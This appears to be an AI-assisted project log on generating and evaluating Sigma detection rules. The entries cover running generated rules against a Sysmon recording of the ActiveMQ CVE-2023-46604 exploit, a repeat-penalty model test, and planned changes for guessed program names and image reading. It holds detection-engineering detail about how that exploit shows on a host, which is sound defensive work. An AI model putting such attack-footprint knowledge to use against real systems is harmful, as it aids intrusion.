  corpus case's expert rule, Hayabusa's own pack. Each rule runs on its own in Hayabusa (the result) and Zircolite
  (the cross-check), through `compare_engines.compare_rule`.
- **Not testable, never 0:** a rule that does not parse, that an engine cannot run, or whose Sysmon copy asks for a
  kind of event the recording does not hold. The kind is read from the converter's own copy of the rule (its
  `Channel` and `EventID` block), not from a table in this tool.
- **The baseline:** every rule also runs on it, and its matches there go in the rule's row.
- **Over the generations:** caught in how many, and in most of them (2 of 3).
- `pack_on_recording`: the step that asks Zircolite for the events' database is now a function both tools use; its
  26 tests pass unchanged.
- Suite: 1,330 pass.

**Its limit, stated in the tool:** it reads one Sysmon export per attack. A rule with no Sysmon copy (a Security-log
or PowerShell-log rule) is not testable in it. Other channels are added when the first recording with them exists,
their attack events fixed in a log entry first, as the protocol says.

**The check on the ActiveMQ recording** (`activemq-cve-2023-46604-sysmon.evtx`; entry process `java.exe` with
`activemq` in its command line; no window; Zircolite 4.6.0, Hayabusa 4.3.1, rules `97b3fd90c`; local result
`EVTX Examples/results/attack-on-recording-activemq-check-2026-11-12.jsonl`):

| | R12.5 (2026-11-05) | this tool |
|---|---|---|
| events | 17,691 | 17,691 |
| entry process starts | 17503, 17528 | 17503, 17528 |
| processes; attack events; counted | 8; 11; 9 | 8; 11; 9 |
| `conhost` events, not counted | 17661, 17666 | 17661, 17666 |
| the pack: loaded; after the channel filter; rules that matched | 4,689; 2,307; 29 | 4,689; 2,307; 29 |
| the pack catches | one rule at medium, record 17660 | "Shell Process Spawned by Java.EXE", medium, record 17660, no other event |
| our 15 rules of then | 0 caught | 0 caught |

- **It reproduces R12.5.** The 15 rules were run again here, each on its own in both engines; R12.5 took them from
  R12.3's rows.
- **New with this tool:** 9 of the 15 are not testable on this recording. Their Sysmon copies ask for network
  events (8 rules) or file events (1), and the recording holds process events only (kinds 1, 4, 5, 16). R12.5 had
  counted them as run with no match. The other 6 ran; both engines found the same events for each.
- The rule of 10-23 that matches 1,470 events is here too: the 2 `conhost` events and 1,468 others.

**Next:** R14.1, the user's list of attacks; R14.3, ActiveMQ through today's pipeline, three generations.

## 2026-11-12 — R14.3 `[DEMO]` (the user: "lets run the ActiveMQ in todays pipeline"): caught in 0 of 3 generations; the experts' generic rule catches the first step; the report never names the programs the attack runs as

**The run.**
- **The report:** Rapid7's analysis post (`https://www.rapid7.com/blog/post/ra-cve-2023-46604-analysis/`), the input of
  the 10-23 and 10-27 "analysis blog" runs, which the log calls an independent analysis, not the attack recipe.
  - Saved once as the harness's snapshot (533,220 bytes; 19,990 characters of text; not in git, as every snapshot).
  - The page links no GitHub code, so the PoC stage had nothing to fetch, and no code snapshot was made.
- **The case:** ActiveMQ is not in the corpus: SigmaHQ has no rule for CVE-2023-46604. The one-case manifest
  `eval/r14/activemq_manifest.jsonl` names "Shell Process Spawned by Java.EXE" as the rule the harness needs.
  - That is the generic rule that caught the attack in R12.5. The harness's scores against it are not used.
  - The manifest sits outside `eval/manifest*.jsonl`. The first name matched that pattern, and the frozen-corpus
    test (which checks every corpus manifest) failed in the preflight; moved, the preflight passed: tests 1,330,
    smoke CITABLE.
- **Generation:** `main` at `4c8d3de`, `qwen3-coder:30b`, web search off, one request at a time.
  - Three generations: 3, 5 and 3 rules; 84 s, 166 s, 86 s.
  - Each CITABLE, no answer cut. Rows `eval/results/r14_activemq_gen{1,2,3}.jsonl`.

**On the recording** (`eval/attack_on_recording.py`; entry process `java.exe` with `activemq` in its command line, as
in R14.2; local result `EVTX Examples/results/r14-activemq-today-2026-11-12.jsonl`):

| | rules | ran | not testable | caught |
|---|---|---|---|---|
| generation 1 | 3 | 1 | 2 (network 1, file 1) | no |
| generation 2 | 5 | 2 | 3 (network 1, file 1, not converted 1) | no |
| generation 3 | 3 | 1 | 2 (network 1, file 1) | no |
| the experts' rule "Shell Process Spawned by Java.EXE" | 1 | 1 | 0 | yes: record 17660, no other event |
| Hayabusa's pack (29 rules matched something) | | | | yes: the same rule, 17660 |

- **Caught in 0 of 3 generations.** The 4 rules that ran matched no event of the recording at all, attack or other.
- The rule that could not be converted reads an HTTP request.
- Both engines found the same events for every rule that ran.

**Why, from the rows** (descriptive; ActiveMQ is a design case):
- **The attack-vector step's host footprint, in all three generations:** "`activemq.exe` starts `java.exe`" in
  `process_creation`, and "`activemq.exe` writes `activemq.log`".
- **On Windows the ActiveMQ server is `java.exe`** (its command line names ActiveMQ), and in the recording that server
  starts `cmd.exe` (R12.5). No `activemq.exe` runs on the recording.
- **The rules follow the footprint.** Generations 2 and 3 wrote a parent-process rule, as Change 54 asks for, with
  `ParentImage|endswith: \activemq.exe`. Three rules ask for `ClassPathXmlApplicationContext` in a command line: the
  Java class through which the code runs, which no command line holds.
- **The report does not name the programs.** In its text: `java.exe` 0, `cmd.exe` 0, `activemq.exe` 0, `activemq.bat` 0,
  `ProcessBuilder` 3, `ClassPathXmlApplicationContext` 9, `windows` 1. It explains the bug in the code, not what the
  attack leaves on a host.
  - So the footprint is the model's guess. It names a program after the product, which the step's prompt does not
    stop.
  - The rule that catches the attack is general knowledge: a shell under any Java process, written in 2021.
- **What it suggests, not planned:** when the report does not say which program the software runs as, the
  attack-vector step could say so and mark the step as inferred, as it already marks patterns `inferred_from_class`.
  Or retrieval could bring the behaviour rules for the product's runtime. D1 found retrieval had the generic rule and
  did not bring it. Any change is tested on cases other than ActiveMQ.

**Not testable here: 7 of the 11 rules** (6 need network or file events, which this recording does not hold; 1 not
converted). The user has turned on Sysmon's network events on the VM (2026-11-12). A new ActiveMQ recording with more
channels would make the 6 testable; the rules of these three generations can run on it without being generated again.

**A slip, and a defect it showed** (`eval/build_snapshots.py`):
- Saving the page, my script fetched before it read the robots check. The check said "disallowed".
  - The cause: Rapid7 answers 403 to robots.txt for Python's default agent, and Python's robots parser treats a 403
    as "disallow everything".
  - Read directly, Rapid7's rules disallow `/impartner.html` and some query-string URLs only, so the post is allowed.
- **The defect:** `RobotsCache` says it "fails open", but on a 403 it fails closed. The corpus build may have skipped
  pages as robots-blocked that were not (its `urls_robots_blocked` count). How many is not known. Not fixed; in the
  plan's Inbox.

## 2026-11-12 — The repeat-penalty test, part 1 (after the lab's OK; the user: "Lab said ok"): the loop recurs without the penalty and is gone with it; part 2 started and stopped at once, another user's model on the Spark

**The copy** (11:23, Ollama's create call through the tunnel: `qwen3-coder-next-rp` from `qwen3-coder-next:latest`,
parameter `repeat_penalty 1.05`):
- **Ollama's own report:** "using existing layer" twice, "creating new layer" once (the parameters), "writing manifest",
  "success". So the weights are not stored twice. `/api/tags` lists 51.7 GB for both, because the listing counts the
  layers each one uses.
- **Read back** (`/api/show`): digest `2aa1d95823a9`; parameters `repeat_penalty 1.05`, temperature 1, top_k 40, top_p
  0.95. The original's are the same without `repeat_penalty`. Same architecture, size and quantisation.
- **The preflight** with `OLLAMA_MODEL=qwen3-coder-next-rp:latest` passed at 11:25 and again at 13:58: context
  131,072; tests 1,330; smoke CITABLE.

**Part 1, Turla (`c601f20d`), every stage on the bigger model, code `1bad412`, one request at a time:**

| | model | analysis answer | cut | indicators (distinct) | rules | seconds |
|---|---|---|---|---|---|---|
| the probe (00:40) | `qwen3-coder-next:latest` | 12,288 tokens, 234 s | yes | 171 (32) | 3 | 448 |
| the control (11:34) | `qwen3-coder-next:latest` | 12,288 tokens, 235 s | yes | 171 (32) | 2 | 432 |
| the copy (14:08) | `qwen3-coder-next-rp:latest` | 5,333 tokens, 126 s | **no** | 44 (43) | 7 | 316 |

- In both cut runs one indicator value occurs 140 times. In the copy's, one value occurs twice.
- The copy's row is CITABLE; no call was cut.
- Our own model listed 56 indicators on this case in the last session (`c62pkg_B-c62.jsonl`).
- The copy's run was first stopped at 11:45, when the user left (its output empty, nothing kept), and run again at
  14:08.
- The control repeated the probe's analysis to the token. The bigger model at T = 0 gave the same answer twice here,
  unlike ours (the noise table above). One case; not a measure.

**Reading, as fixed in the plan:** "the control loops again and the variant does not: the penalty is the likely fix.
Go to part 2."

**Part 2 started at 14:14:40 and was stopped 14 s later.**
- Checked just before the start, the Spark had another lab member's model loaded (`glm-4.7-flash`). My command
  printed the check and started the run without waiting on it. That is a slip: the start should depend on the check.
- No row was written. Afterwards no model was loaded, ours included, so most likely no request had been sent. That
  is not certain, because the runner's output is buffered.
- **Part 2 waits** until the Spark is free. From now on the start command itself refuses to start while another
  model is loaded.

## 2026-11-12 — Change 63 planned (the user: "I like that, the attack step should say when it's guessing a program name"): each program a footprint step names is checked in code — in the report, a program SigmaHQ's rules name, or neither — and the step is asked again once for a name in neither; not built

**Why** (R14.3, entry above):
- In all three ActiveMQ generations the host footprint said "`activemq.exe` starts `java.exe`". No such program runs:
  the server is `java.exe`, and it starts `cmd.exe`. The report names no program.
- The attack-vector prompt defines the actor as "the program that acts, as the text names it; for an exploited
  service, the service's own program". With no program in the text, the model built one from the product's name.
  Nothing marks the guess, and the rules followed it.

**How often, on the last session's B rows** (`c62pkg_B-c62.jsonl`, the backend on `main`; ad hoc reading, not cited;
a committed measure is part of the build):
- 117 footprint steps in 42 cases name 128 programs (Windows-style names) as actor or target.
- **In the report** (the hand-off measure's `grounded`): 72.
- **Not in the report but a program SigmaHQ's rules name:** 42. These are SigmaHQ's 3,104 main rules, programs in
  their process and file fields, 2,406 names.
  - Examples: `spoolsv.exe`, `winword.exe`, `cscript.exe`, `svchost.exe`.
  - These are guesses from knowledge, and mostly plausible ones.
- **In neither:** 14. 12 are targets, mostly the attack's own files (DLL and driver names); 2 are actors, both one
  DLL in one case.
  - `activemq.exe` would be in neither: SigmaHQ's rules never name it; they name `java.exe`.
- Of the 56 names not in the report, the step marked 1 as inferred.
- **So:** the step seldom says when it guesses. Most guesses are programs SigmaHQ knows, and an invented actor like
  ActiveMQ's is rare on the tuning set. The change is aimed at reports that explain a bug in code, as ActiveMQ's
  does. On the gate set its measures may barely move; the real-attack recordings (R14) are where it shows.

**The change:**
1. **The actor's definition is rewritten.**
   - The actor is the program as the system's process log records it (its executable).
   - For an exploited service, it is the program the service runs as, which can be a runtime the service runs on
     rather than a program named after the product.
   - When the text does not name it, the step says so with `actor_named: false`.
   - Worked examples keep placeholders only, as in Changes 27, 30 and 39. No real program names are added to the
     prompt, and nothing from ActiveMQ.
2. **Code checks every program name** in a step's actor and target:
   - **in the report:** found in the report's text (the hand-off measure's `grounded`);
   - **known:** not in the report, but a program SigmaHQ's rules name in their process or file fields (read from
     `data/sigma/rules` at start-up, as Change 51 reads its log-source table);
   - **neither.**
   - Code also records where the model's `actor_named` and the check disagree. No list of programs is written in
     code.
3. **A name in neither, as an actor, gets one follow-up call to the attack-vector step.**
   - The step gets its own words back with the reason ("`X` is not in the report and no SigmaHQ rule names a
     program `X`").
   - It is asked to name the program as the log records it, or to say it cannot.
   - Its answer replaces the step's actor and is checked again. A second miss stays as it is, marked.
   - Only actors are asked again: a target in neither is usually the attack's own file and is kept.
4. **The rule writer sees the mark** beside each footprint step's program: "named in the report", "not in the report
   — a program SigmaHQ's rules name", or "a guess: in neither". Instruction 2b gains one sentence: a rule on a step
   whose actor is a guess must not rest on that name alone.
5. **Recorded per case:** each program name with its mark, the model's `actor_named`, the follow-up call (asked,
   answer, its mark), and the steps the writer was given.

**Not changed:** the candidate patterns and their marks, the analysis, the evidence list, review, the coverage check.

**Measures, fixed now:**
- **Offline:** tests first; the prompt-fingerprint tests change only where the actor's definition and instruction
  2b change.
- **Live check:** two tuning cases plus ActiveMQ (`eval/r14/activemq_manifest.jsonl`, a design case): CITABLE; the
  marks recorded; the follow-up call made only for an actor in neither. `[DEMO]` Does ActiveMQ's footprint now name
  the program the server runs as?
- **The session:** two versions interleaved on the 86 gate cases (tuning 42 + confirmation set 2 44), one run each,
  one request at a time, about 6.5 hours. A = `main`, B = A + Change 63.
- **Mechanism (primary):** actor program names in neither, B against A, summed over the cases. B must have fewer.
  - Expected to be small on these cases (2 in 42 on the B rows above), so it is reported as counts, with no test.
  - The real-attack recordings are the main evidence for this change.
- **Mechanism (secondary, descriptive):** the share of program names in the report, known, or in neither; the
  follow-up calls made, and their answers' marks; how often `actor_named` and the code's check agree.
- **No harm (gate):** S1r, S3u and S5u paired, bootstrap 95% CI not entirely below 0; cases with a parent-process
  rule not lower at exact McNemar p < 0.05.
  - `[DISCLOSE]` The noise table (2026-11-12): two runs of the same code differ by +0.047 on S5u with a CI that
    excludes 0, and by 21 against 15 on M2.
  - **A failed gate is therefore rerun once** (both versions, the same 86 cases) before it counts as harm. The
    rerun is fixed here, not decided after seeing the numbers.
- **Watched:** rules per case; rule health (values in the report, fields SigmaHQ never uses); S5v precision.
- **After the session `[DEMO]`:** the ActiveMQ recording (and its new recording with more channels, when the user
  has made it), three generations, `eval/attack_on_recording.py`.
- **Keep Change 63 if** the gate holds and the mechanism does not get worse. The plan does not ask for a score rise:
  the change is meant for reports the gate set has few of.

**Order:** after the user's OK, build on its own branch and checkout (tokenizer link); the live check; the session;
the reading; the recording demo.

## 2026-11-12 — The repeat-penalty test, part 2 (the user: "start"): no answer cut, but the rule writer's YAML does not parse in 2 of 3 cases; no session, by the plan's rule

**The run.**
- **Started 14:29:59,** with no model loaded on the Spark and nothing of ours running. The script itself checks again
  and refuses to start while another model is loaded. Code `28e64fa`.
- **Every stage on `qwen3-coder-next-rp:latest`:** the three cases `17ce9373`, `c5a178bf`, `c601f20d`, one request at
  a time. 12.3 minutes (256 s, 214 s, 267 s). Rows `eval/results/rp_three.jsonl`.

**The checks** (all must pass):

| check | result |
|---|---|
| every call recorded with the copy | yes (17 calls) |
| CITABLE, no failed call | yes |
| no answer cut | **yes**: none, where the probe on the plain model had 2 |
| the attack-vector answer `ok`; the analysis's indicators with a log source | yes, in all 3 |
| review's answer read | **no, in 2 of 3** (`17ce9373`, `c601f20d`: no review record) |
| the first rule runs | **no, in 1 of 3** (`17ce9373`; S1r 0.667) |
| the Notes' reasons read | `17ce9373`: none of its 25 items has a reason or is in a final rule; its notes go rule by rule, not item by item |

**What failed: the rule writer's YAML.**
- Both cases have errors "mapping values are not allowed here": an unquoted colon inside a rule's `description`.
  Examples: `… host footprint step: "user-mode application loads …` and `… dropper (MD5: d7ca…`.
- The pipeline asked again once for invalid rules, as it does, and the second answer had the same fault. Review then
  had no readable answer to record. In `c601f20d` no review call was made.
- **How often, from the rows:**

  | run | model | cases with this error |
  |---|---|---|
  | the last three sessions (126 case-runs) | ours | 0 |
  | the probe (3 cases) | the plain bigger model | 0 |
  | this run (3 cases) | the copy | 2 (5 errors) |

  - `[UNMEASURED]` A possible cause is the penalty itself. It penalises tokens that already occurred, and YAML repeats
    its quotes and structure. Three cases do not show it.

**Descriptive, beside our model's rows on the same cases** (`c62pkg_B-c62.jsonl`; not cited):

| | `17ce9373` | `c5a178bf` | `c601f20d` |
|---|---|---|---|
| items in a final rule | 0 of 25 (ours 3 of 14) | 3 of 10 (ours 8 of 9) | 9 of 43 (ours 2 of 49) |

**By the plan's rule** ("any check fails: no session; the user chooses between the writer-only design and stopping
the model question"):
- **No session with every stage on the bigger model.**
- The failure is in the rule writer, the stage the writer-only design would also put on the bigger model.
  - Without the penalty it looped once in three cases (the probe's regeneration).
  - With it, its YAML failed in 2 of 3.
- So the writer-only design does not avoid this failure. Making the bigger model work with these prompts would mean
  tuning the prompts or settings for it: a project of its own.
- `[DISCLOSE]` For the thesis: with the prompts tuned on `qwen3-coder:30b`, the bigger model in the same family
  either repeated itself to the output limit (no penalty: 2 of 3 cases) or broke the rule format (with our model's
  penalty: 2 of 3 cases). Three cases each.
- The copy `qwen3-coder-next-rp` stays on the Spark (no extra space) until the user decides.

## 2026-11-12 — The model question stopped (the user: "yes, stop it"); the pipeline stays on `qwen3-coder:30b`

- **Decided** after the repeat-penalty test (entry above). No session with the bigger model, and no writer-only
  design. All stages stay on `qwen3-coder:30b`.
- **For the thesis** `[DISCLOSE]`: a bigger model of the same family (`qwen3-coder-next`, 79.7B) did not work with
  prompts tuned on ours.
  - Without a repeat penalty it repeated a string to the output limit (2 of 3 cases).
  - With our model's penalty (1.05) the loops stopped, but its rules' YAML did not parse (2 of 3 cases), an error
    ours made in 0 of 126 case-runs.
  - Three cases each; what the bigger model could do with prompts tuned for it is not measured.
- The copy `qwen3-coder-next-rp` stays on the Spark until the user decides; it holds no second copy of the weights.

**The lab (reported by the user, 2026-11-12):** "I am working with someone at the lab we can load 2 models". With
two models loaded at once, a vision model can read a report's images next to `qwen3-coder:30b` without swapping. The
setting is read back the first time it is used: `/api/ps` showing both.

## 2026-11-09 (EST) — Change 56 planned: read the images in the article with a vision model (reader chosen by the user); not built, not run

**Why:** the page reader keeps the text, the `<pre>`/`<code>` blocks and the figure captions, and drops every image
with its alt text (`stage_preprocess._extract_page_content`). A report that shows commands or code only as screenshots
loses them before any model sees the page. The one image path is a file the user attaches in the chat, and in the
all-local setup it is skipped without an error: `OllamaLLMClient.make_image_part` returns None (qwen3-coder has no
vision). The reading prompt exists (`IMAGE_TRANSCRIPTION`, kept in the prompt audit of 2026-10-26). An ad-hoc count
today (not cited; the committed finder below redoes it): of the 42 Windows/Linux tuning cases, 40 have images inside
the article after the pipeline's own clean-up, 321 different images in all, 175 with at most 8 per page; in 20 cases
the page text has no code block. Upper bound: diagrams, photos and some promo images are counted.

**Reader (user, 2026-11-09):** a vision model on the Spark, not OCR on the Mac. First choice `qwen3.6` (vision; on the
Spark at the 2026-09-13 check), run with thinking off; fallback `gemma3:4b`. The Spark keeps one model loaded
(`OLLAMA_MAX_LOADED_MODELS=1`): in the app a report with images switches models twice (its images are read first, then
the pipeline runs on qwen3-coder); the user asks the lab whether two models may stay loaded. The general model stays
qwen3-coder in this change.

**The change:**
1. **Find:** the images inside the article (`<article>` or `<main>` when the page has one), after the same removals as
   the text; page order; no SVG, icons, logos, avatars, badges, tiny images or thumbnails that link to another page;
   at most 8 per page (a setting).
2. **Fetch:** into memory; http(s) only, image types only, at most 5 MB, opened with Pillow's pixel limit, converted to
   PNG with the long side at most 1,600 px; 10 s timeout; a failed image is skipped and recorded.
3. **Read:** one image per request to the vision model, temperature 0, thinking off. `IMAGE_TRANSCRIPTION` revised:
   copy exactly the text in the image that matters for detection (commands, code, file paths, process names, registry
   keys, network indicators, log lines); add, complete or correct nothing; unreadable characters as `[?]`;
   `is_technical: false` for anything else. The local client gains the image part (base64) and a separate vision model
   name. Change 49's ceiling counts the text as now plus a fixed allowance per image, set from Ollama's own count in the
   live check.
4. **Place:** each technical reading goes where the image is in the page (in place, as code is since Change 61;
   before Change 61 the code section came first) as a fenced block labelled with the figure caption or alt text and "read from an image; may
   contain reading errors". The PoC stage already takes the code blocks from that text: no other stage changes. An
   image attached in the chat uses the same reader.
5. **Record** per case: images found, fetched, read, technical; characters added; which readings reached the PoC stage.
6. **Switch:** reading on or off (a setting in the app; in the evaluation, below).

**The evaluation never reads images live:**
- A one-off tool lists the article images of the cases' saved pages with the finder of step 1 (so the list is what the
  stage will ask for), asks each server for the file size only, and after the user's OK downloads them once into a
  gitignored folder, like `eval/snapshots/`; its manifest (URL, file, bytes, SHA-256, status, date) is committed.
  Images that are gone are recorded as missing, not replaced.
- One reading pass on the Spark, one request at a time, after the three-arm rerun: every listed image is read once and
  saved with the model, its digest and the prompt version; the time is recorded. Runs replay the saved readings, as
  they replay the saved pages; a run with reading on stops if a reading is missing (no silent fallback: the lesson of
  the missing tokenizer, entry above).

**Measures, fixed now:**
- **Step 1, reading check (before any A/B):** 20 images the reader marked technical and 10 it skipped, drawn at random
  (seed 0) from the tuning cases' readings; the user compares each reading with its image. **Pass if** no reading holds
  an invented string, at least 16 of the 20 have every detection-relevant string right (spacing ignored), and at most
  1 of the 10 skipped shows such text. On a fail: one prompt revision or the fallback model, then a fresh sample of the
  same size (the first one not reused); a second fail stops the change and the user decides.
- **Step 2, live:** a 2-case check with the saved readings (`summarise` CITABLE, readings in the prompts, no refused
  prompt); one URL of the user's choice through the app with live reading (time per report, the model switches;
  descriptive).
- **Step 3, two arms interleaved one case at a time** on the 42 tuning cases: A = `main` as it stands after the
  decision on Changes 55 and 54, reading off; B = A + Change 56 with the saved readings. Neither arm sends an image
  request. About 4.5 hours, one request at a time.
- **Image cases**, fixed from the readings before the run: the cases with at least one technical reading.
- **Mechanism (primary), on the image cases:** the expert rule's values that the page text lacks (at least 6
  characters, as `eval/web_effect.py` defines them) and a reading holds, called **image-only expert values**, and
  whether the rules have them, per arm (first rule; any rule descriptive). A new tool on `web_effect.py`'s functions,
  tests first.
- **Keep Change 56 if:** B has more image cases than A with at least one image-only expert value in the first rule
  (exact McNemar reported; an effect is claimed only at p < 0.05); no gated score (S1, S1r, S3u, S5u) is lower with
  its 95% CI entirely below 0 over the 42; and B has no more refused prompts or failed calls than A. If fewer than 5
  image cases have any image-only expert value, the A/B cannot show the mechanism: it is reported as descriptive,
  nothing is claimed, and the user decides on design grounds (as with Change 51).
- **Descriptive:** characters added per case, readings that reached the PoC stage, time per case.

**Not in this change:** the general model (a model change is its own test: qwen3.6 with thinking failed the no-harm
gate on 2026-10-17; with thinking off it is untested); PDFs; SVG; the PoC stage's limits (5 snippets, 2,000
characters each).

**Order:** tonight's rerun and the decision on Changes 55 and 54 first. The offline build (tests first; its own branch
in its own checkout, so the main checkout stays on `main` for the harness) may start before. Then the size check and,
after the user's OK, the download (no VPN needed); the reading pass on the Spark (VPN); step 1; step 2; step 3; the
measures; the user decides.

## 2026-11-12 — Change 56's plan confirmed with updates (the user: "Yes, confirm it"); not built

**The entry above** is the plan of 2026-11-09, as written then. It was kept out of the log's commits until the user
confirmed it ("lets wait on that change 56 plan", 2026-11-11). It is committed now, unchanged, with this entry
after it.

**What changes, confirmed today** (each replaces the matching part of the plan above):
- **Two models loaded** (the lab, reported by the user 2026-11-12): the vision model reads next to `qwen3-coder:30b`.
  - No model switch in the app, and none in the reading pass.
  - The first use reads the setting back: `/api/ps` showing both models.
  - The plan's "the user asks the lab whether two models may stay loaded" is resolved.
- **The reader** (on the Spark 2026-11-12):
  - `qwen3.6:latest` (`07d35212591f`, 36.0B, vision, thinking), with thinking off through `reasoning_effort: "none"`
    (measured 2026-10-16). Fallback `gemma3:4b` (`a2af6cc3eb7f`).
  - Each keeps its own sampling defaults; `qwen3.6`'s include `presence_penalty 1.5`.
  - After the bigger coder's loops (2026-11-12), every reading's output tokens are recorded, and a cut reading is
    marked cut and not used.
- **A** = `main` as it stands now (Changes 57–62 merged), reading off. B = A + Change 56 with the saved readings.
- **The cases:** the gate set fixed on 2026-11-12: 86 = tuning 42 + confirmation set 2 44.
  - The images of the 86 are listed, sized, downloaded once after the user's OK on the sizes, and read once.
  - Step 1's reading check draws from the tuning cases' readings only: case-by-case reading stays on the 42.
  - The session takes about 6.5 hours for two versions.
- **Noise** (the noise table, 2026-11-12): **a failed gate is rerun once** (both versions, the same cases) before it
  counts as harm, as in Change 63's plan. The primary's McNemar is reported beside the same-code spread of that
  table (12 of 87 values flip between two runs of the same code).

**The order, from today:** the offline build first (tests first; its own branch and checkout). Then the image list
and sizes; the user's OK on the download; the reading pass; step 1 (the user's check); step 2; the session.
- **Proposed, not decided:** if Change 63 is built by then, one session with three versions (A, A + 56, A + 63),
  each change against the same A: about 10 hours instead of 13 for two sessions. The user decides before the session.

## 2026-11-12 — Change 56 built offline (the user: "Yes, build it") on `change56-image-reading` (`4c035a3`); not run

**Where:** its own branch and checkout (`../SigmaAssistant-c56`, tokenizer link), from `main` at `4ce7901`.

**What was built,** step by step as the plan numbers them:
1. **Find** (`backend/pipeline/images.py`): the article's images (`<article>`, else `<main>`, else the page), after
   the page reader's own removals (now one function, `remove_non_content`, used by both). In page order.
   - Skipped: SVG and `.ico` files; names, classes or ids saying icon, logo, avatar, badge, emoji, sprite or gravatar;
     images under 100 px by their own size attributes; thumbnails that link to another page (a link to an image file
     is taken as the full-size image); images inside a code block; duplicates; `data:` addresses.
   - A lazy loader's attribute or the largest `srcset` entry is read before `src`. At most 8 per page.
2. **Fetch:** http(s) only; `image/*` types except SVG; at most 5 MB (header and body); decoded only under 50,000,000
   pixels; converted to PNG with the long side at most 1,600 px; 10 s; every failure is skipped with its reason.
3. **Read:** one image per request, temperature 0, under the stage name `image_reading`.
   - The local client sends a request that carries an image to `OLLAMA_VISION_MODEL` (default `qwen3.6:latest`),
     always with thinking off. Every other request is sent exactly as before (a test checks it).
   - The request ceiling counts an allowance per image, `IMAGE_TOKEN_ALLOWANCE` = 4,096 for now: the live check sets
     it from Ollama's own count, as the plan says.
   - `IMAGE_TRANSCRIPTION` is rewritten: copy exactly; add, complete or correct nothing; `[?]` for an unreadable
     character; `is_technical: false` for anything else; the caption only to tell what the image is.
   - A cut, failed, refused or unreadable answer is recorded and not used.
4. **Place:** the page reader marks a usable reading where its image is, with the same marks as code since Change
   61, so it survives the cut as code does. Each is a label line ("[Image: <caption or alt> — read from an image; may
   contain reading errors]") and a fenced block. The PoC stage's code finder takes it with no change.
5. **Record:** per case (`image_reading`): per page, the images found, read, technical and placed; per image, its
   status, reason, characters and key; the characters added; and which readings the PoC stage analysed (the PoC stage
   now records its analysed snippets' keys, record only).
6. **Switch:** `IMAGE_READING=on` turns live reading on in the app; unset, it is off.
   - The harness never reads live: `run_eval.py --image-readings FILE` replays saved readings, and without it no
     image is read, whatever the settings say. A reading the file lacks stops the run.
   - A chat-attached image is read through the same reader, and only when reading is on.

**The evaluation's tools:**
- `eval/list_images.py`: lists the gate set's images with the stage's own finder; `--sizes` asks each server for
  headers only; `--download`, after the user's OK, writes `eval/image_snapshots/` (gitignored) and the manifest
  `eval/image_manifest.jsonl`.
- `eval/read_images.py`: the reading pass, resumable, each reading saved with the model, its digest and the prompt's
  version; a missing image is written as `missing`.

**Checks:**
- Tests first: `tests/test_change56_image_reading.py`, 42, all failing before the code. The suite on the branch:
  1,372 pass. The 4 that need local data were run with the saved pages and SigmaHQ's rules linked in.
- **With reading off, the page text is identical to `main`'s on all 378 saved pages.** It is identical too when
  every image has a reading that is not technical. Each compared in its own process, by SHA-256 of title and text.

**Left before the session, harness side, on `main`, tests first:** with `--code`, each case runs in a worker process
(`eval/old_code.py`), and the saved readings have to reach that worker.

**Next, as the plan orders them:**
1. the image list and sizes of the 86 cases (headers only);
2. the user's OK on the download;
3. the reading pass on the Spark, with both models loaded (the lab's two-model setting read back);
4. step 1, the user's check of 30 readings;
5. step 2, the live check;
6. the session.

## 2026-11-13 — Change 56: the gate set's images listed and sized (the user: "lets continue"); nothing downloaded

**Listed** with the stage's own finder (`eval/list_images.py` on `change56-image-reading` at `4c035a3`, from the
saved pages; no network): the 86 gate cases (tuning 42 + confirmation set 2 44, Windows/Linux scope).
- **257 different images.** 75 of the 86 cases have at least one; per case median 4, at most 13 over a case's
  pages; 39 sites; 57 images belong to more than one case.

**Sized** (headers only, one request at a time, no body read; `--sizes`; `eval/results/image_list_gate86.json`):
- **Usable** (HTTP 200 and an image type): 245 — PNG 149, WebP 57, JPEG 38, GIF 1.
  - Size known for 220: 45,582,944 bytes in all (45.5 MB); median 99 KB; the largest 2.04 MB; none over 5 MB.
  - Size not given by the server: 25. The download stops any image at 5 MB.
- **Not usable:** 12, in 11 cases. 10 answer with a web page, not an image (a repository page for an image, a
  documentation site's image links, one site's resized-image addresses); 2 are gone (HTTP 404). As the plan says,
  they are recorded as missing at the download, not replaced.

**Next:** the user's OK on the download (245 images, about 45.5 MB plus at most 25 of unknown size, from 39 sites,
into the gitignored `eval/image_snapshots/`; the manifest `eval/image_manifest.jsonl` committed).

## 2026-11-13 — Change 56: the gate set's images downloaded once (the user: "we will know like from which report are each image ? if yes, download them"); 249 saved

**First, the user's question:** each image's report. The list already had, for each image, its cases and the report
pages it was found on. The download manifest now carries both (`eval/list_images.py`, `d1af05c` on the branch,
tests first). The images and the manifest go to the main checkout (`--root`), so they outlive the branch's checkout.
`eval/image_snapshots/` is gitignored on `main` too (`567b8dc`).

**The download** (one request at a time, each image once; `eval/image_manifest.jsonl`, committed):

| status | images |
|---|---|
| saved | **249** (47,439,810 bytes; the largest 2.04 MB) |
| not an image type (a web page) | 6 |
| HTTP 404 | 2 |

- 249, not the size check's 245: some servers answer a header request with a web page and the image itself with
  an image.
- All 249 files on disk match the manifest's SHA-256.
- Every line names its cases and its report pages.
- 71 of the 86 cases have at least one saved image. 4 more have images, but none usable.

**Next:** the reading pass on the Spark, `qwen3.6:latest` with thinking off, both models loaded, one request at a
time. Its length is not known yet: the first images read give the rate.

## 2026-11-13 — Change 56: the reading pass (the user: "Yes, start it"); 134 technical readings; the user's check drawn

**The pass:**
- **Settings:** `eval/read_images.py` on the branch at `d1af05c`, 15:10–15:34, the Spark free when started (no model
  loaded, GPU 0 %). `qwen3.6:latest` (`07d35212591f`), thinking off, one request at a time; prompt version
  `f9058e382184`. The pass's own file: `eval/results/image_readings_gate86.jsonl` (SHA-256 `90a2b74627bc7e1b…`).
- **Time:** 23.7 minutes for 249 images; median 3.0 s, mean 5.7 s, the longest 174.7 s (a cut reading).
- **Size:** Ollama's own count of a request (text and image): median 843 tokens, at most 2,768. So
  `IMAGE_TOKEN_ALLOWANCE` = 4,096 per image is above every request seen and stays.
- **Two models loaded: not in effect.** Our model was loaded first (6.1 s); when the vision model loaded, Ollama
  unloaded ours, and only `qwen3.6:latest` (26.2 GB) stayed. The lab's two-model setting (reported 2026-11-12) does
  not hold yet. It does not matter for the pass, which uses the vision model only. In the app, live reading would
  swap models for every report with images.

**The pass's results** (257 entries):
- read 243 (technical 131); missing 8 (not downloaded); unreadable answer 3; cut 2; failed 1.
- **The 3 unreadable answers were our parser's, not the model's.**
  - 2 had real line breaks inside the JSON text, which the prompt asks for and strict JSON rejects.
  - 1 had a Windows path, `NT AUTHORITY\NETWORK SERVICE`, an invalid JSON escape.
